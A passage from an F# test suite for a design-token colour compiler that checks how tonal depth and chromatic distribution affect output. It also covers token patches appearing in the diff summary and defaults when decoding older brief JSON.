                  let b =
                      { FuaranReference.defaultBrief with
                          IdentityHue = Some 200.0
                          TonalDepth = d }

                  let _, res, _ =
                      Compiler.compileBrief FuaranReference.spec b |> unwrapOk "depth brief"

                  Oklch.tryFromHex res.Light.Sunken.Baselines.SurfaceBg |> Option.get |> _.L

              let lLow = compileDepth 0.0
              let lMid = compileDepth 0.5
              let lHigh = compileDepth 1.0
              Expect.isGreaterThan lLow lMid "TonalDepth 0.0 Light.Sunken is lighter (closer to Canvas) than 0.5"
              Expect.isGreaterThan lMid lHigh "TonalDepth 1.0 Light.Sunken steps deeper than 0.5"

              // 5. ChromaticDistribution Restrained vs Expressive adjusts wash/chrome chroma
              let compileDistro dist =
                  let b =
                      { FuaranReference.defaultBrief with
                          IdentityHue = Some 195.0
                          IdentityChroma = Some 0.14
                          ChromaticDistribution = dist }

                  let _, res, _ =
                      Compiler.compileBrief FuaranReference.spec b |> unwrapOk "distro brief"

                  Oklch.tryFromHex res.Light.Canvas.Tones.Brand.SubtleBg |> Option.get |> _.C

              let cRestrained = compileDistro ChromaticDistribution.Restrained
              let cExpressive = compileDistro ChromaticDistribution.Expressive
              Expect.isGreaterThan cExpressive cRestrained "Expressive wash chroma exceeds Restrained wash chroma"

              // 6. Patching a code token and an accent token flows into SemanticDiffSummary
              let _, resPatched, diffSummary, _ =
                  Compiler.patchSpecification
                      FuaranReference.spec
                      specCopper
                      [ SpecPatchOp.SetToken("light.canvas.accent.fg", "color", "#1f2937", None)
                        SpecPatchOp.SetToken("scale.measure", "dimension", "60rem", None) ]
                  |> unwrapOk "patch accent and measure"

              Expect.isTrue
                  (diffSummary.ResolvedColourChanges
                   |> List.exists (fun c -> c.CssVar = "--fuaran-accent-fg"))
                  "Patching light.canvas.accent.fg reports --fuaran-accent-fg in ResolvedColourChanges"

              Expect.isTrue
                  (diffSummary.ScaleChanges
                   |> List.exists (fun (k, _, v) -> k = "--fuaran-measure" && v = "60rem"))
                  "Patching scale.measure reports --fuaran-measure in ScaleChanges"

              Expect.equal resPatched.Spatial.Measure "60rem" "Patched measure propagates into ResolvedSpatial"

              // 7. Backward-compatible decode: pre-3181 ChromaticBrief JSON lacking new fields decodes with safe defaults
              let legacyBriefJson =
                  """{"$type":"ChromaticBrief","designLanguageId":"fuaran-reference","name":"Legacy Brief","version":"1.0.0"}"""

              let decodedLegacyBrief: ChromaticBrief =
                  ChromaticBrief.decode legacyBriefJson
                  |> unwrapOk "decode legacy pre-3181 ChromaticBrief JSON"

              Expect.isNone decodedLegacyBrief.AccentHue "Missing accentHue decodes as None"

              Expect.equal
                  decodedLegacyBrief.ChromaticDistribution
                  ChromaticDistribution.Balanced
                  "Missing chromaticDistribution defaults to Balanced"

              Expect.floatClose Accuracy.medium decodedLegacyBrief.TonalDepth 0.5 "Missing tonalDepth defaults to 0.5"

              Expect.equal
                  decodedLegacyBrief.Spatial
                  SpatialBrief.empty
                  "Missing spatial defaults to SpatialBrief.empty"
          } ]
